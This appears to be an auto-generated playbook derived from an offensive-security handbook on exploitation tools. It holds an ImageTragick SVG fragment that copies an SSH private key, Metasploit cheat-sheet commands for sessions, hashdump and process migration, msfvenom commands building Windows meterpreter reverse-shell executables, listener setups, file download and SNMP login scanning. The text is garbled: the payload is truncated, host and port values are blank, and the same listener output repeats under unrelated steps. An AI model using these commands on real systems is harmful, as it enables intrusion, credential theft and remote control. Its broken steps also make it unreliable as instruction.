# Exploitation Tools

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5117BB6601D1C872`
> Repository: 0xsyr0/Awesome-Cybersecurity-Handbooks
> Original path: handbooks/08_exploitation_tools.md
> Source: https://github.com/0xsyr0/Awesome-Cybersecurity-Handbooks/blob/c5672bdd871a4f128abb237eaf677770874d5651/handbooks/08_exploitation_tools.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

ImageTragick MSL / Polyglot Attack Metasploit searchsploit

## Concept

ImageTragick MSL / Polyglot Attack Metasploit searchsploit

## Objective

Reproduce the documented solution for Exploitation Tools and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- poc.svg
- Executing Payload
- General Usage
- Metasploit through Proxychains

## Tools

nmap, netcat, python, file

## Phases

### analysis: poc.svg

Perform the documented poc.svg step.

```bash
/.ssh/id_rsa)> /dev/shm/id_rsa`;"'>
```

### analysis: Executing Payload

Perform the documented Executing Payload step.

**Expected:** $ convert poc.svg poc.png
$ cp /tmp/poc.svg /var/www/html/convert_images/

### analysis: General Usage

Perform the documented General Usage step.

```bash
sudo msfdb run                           // start database
sudo msfdb init                          // database initialization
msfdb --use-defaults delete              // delete existing databases
msfdb --use-defaults init                // database initialization
msfdb status                             // database status
msf6 > workspace                           // metasploit workspaces
msf6 > workspace -a             // add a workspace
msf6 > workspace -r             // rename a workspace
msf6 > workspace -d             // delete a workspace
msf6 > workspace -D                        // delete all workspaces
msf6 > db_nmap                    // execute nmap and add output to database
msf6 > hosts                               // reads hosts from database
msf6 > services                            // reads services from database
msf6 > vulns                               // displaying vulnerabilities
msf6 > search                              // search within metasploit
msf6 > set RHOST                    // set remote host
msf6 > set RPORT                    // set remote port
msf6 > run                                 // run exploit
msf6 > spool /PATH/TO/FILE                 // recording screen output
msf6 > save                                // saves current state
msf6 > exploit                             // using module exploit
msf6 > payload                             // using module payload
msf6 > auxiliary                           // using module auxiliary
msf6 > encoder                             // using module encoder
msf6 > nop                                 // using module nop
msf6 > show sessions                       // displays all current sessions
msf6 > sessions -i 1                       // switch to session 1
msf6 > sessions -u                     // upgrading shell to meterpreter
msf6 > sessions -k                     // kill specific session
msf6 > sessions -K                         // kill all sessions
msf6 > jobs                                // showing all current jobs
msf6 > show payloads                       // displaying available payloads
msf6 > resource /PATH/TO/FILE/.rc    // load resource (.rc) file
msf6 > set VERBOSE true                    // enable verbose output
msf6 > set forceexploit true               // exploits the target anyways
msf6 > set EXITFUNC thread                 // reverse shell can exit without exit the program
msf6 > set AutoLoadStdapi false            // disables autoload of stdapi
msf6 > set PrependMigrate true             // enables automatic process migration
msf6 > set PrependMigrateProc explorer.exe                        // auto migrate to explorer.exe
msf6 > use post/PATH/TO/MODULE                                    // use post exploitation module
msf6 > use post/linux/gather/hashdump                             // use hashdump for Linux
msf6 > use post/multi/manage/shell_to_meterpreter                 // s
```

### analysis: Metasploit through Proxychains

Perform the documented Metasploit through Proxychains step.

**Expected:** $ proxychains -q msfconsole

### analysis: Generate Payload

Perform the documented Generate Payload step.

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST= LPORT= -f exe -o meterpreter_payload.exe
```

### analysis: Setup Listener for Microsoft Windows

Perform the documented Setup Listener for Microsoft Windows step.

**Expected:** msf6 > use exploit/multi/handler
[*] Using configured payload generic/shell_reverse_tcp
msf6 exploit(multi/handler) > set payload windows/x64/meterpreter/reverse_tcp
payload => windows/x64/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST 
LHOST => 
msf6 exploit(multi/handler) > set LPORT 
LPORT => 
msf6 exploit(multi/handler) > run

### analysis: Setup Listener for MacOS

Perform the documented Setup Listener for MacOS step.

**Expected:** msf6 > use exploit/multi/handler
[*] Using configured payload generic/shell_reverse_tcp
msf6 exploit(multi/handler) > set LHOST 
LHOST => 
msf6 exploit(multi/handler) > set LPORT 
LPORT => 
msf6 exploit(multi/handler) > set PAYLOAD python/meterpreter/reverse_tcp
PAYLOAD => python/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > exploit

### analysis: Download Files

Perform the documented Download Files step.

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST= LPORT= -f exe -o .exe
```

**Expected:** msf6 > use exploit/multi/handler
[*] Using configured payload generic/shell_reverse_tcp
msf6 exploit(multi/handler) > set payload windows/x64/meterpreter/reverse_tcp
payload => windows/x64/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST 
LHOST => 
msf6 exploit(multi/handler) > set LPORT 
LPORT => 
msf6 exploit(multi/handler) > run

### analysis: Download Files (command 2)

Perform the documented Download Files step.

```bash
C:\> .\.exe
```

**Expected:** msf6 > use exploit/multi/handler
[*] Using configured payload generic/shell_reverse_tcp
msf6 exploit(multi/handler) > set payload windows/x64/meterpreter/reverse_tcp
payload => windows/x64/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST 
LHOST => 
msf6 exploit(multi/handler) > set LPORT 
LPORT => 
msf6 exploit(multi/handler) > run

### analysis: Download Files (command 3)

Perform the documented Download Files step.

```bash
meterpreter > download *
```

**Expected:** msf6 > use exploit/multi/handler
[*] Using configured payload generic/shell_reverse_tcp
msf6 exploit(multi/handler) > set payload windows/x64/meterpreter/reverse_tcp
payload => windows/x64/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST 
LHOST => 
msf6 exploit(multi/handler) > set LPORT 
LPORT => 
msf6 exploit(multi/handler) > run

### recon: SNMP Scan

Perform the documented SNMP Scan step.

```bash
msf6 > use auxiliary/scanner/snmp/snmp_login
msf6 auxiliary(scanner/snmp/snmp_login) > set RHOSTS 
msf6 auxiliary(scanner/snmp/snmp_login) > run
```

### enumeration: SNMP Enum

Perform the documented SNMP Enum step.

```bash
msf6 > use auxiliary/scanner/snmp/snmp_enum
msf6 auxiliary(scanner/snmp/snmp_enum) > set RHOSTS 
msf6 auxiliary(scanner/snmp/snmp_enum) > run
```

## Source

- Repository: `0xsyr0/Awesome-Cybersecurity-Handbooks`
- Path: `handbooks/08_exploitation_tools.md`
- Commit: `c5672bdd871a4f128abb237eaf677770874d5651`
- URL: https://github.com/0xsyr0/Awesome-Cybersecurity-Handbooks/blob/c5672bdd871a4f128abb237eaf677770874d5651/handbooks/08_exploitation_tools.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
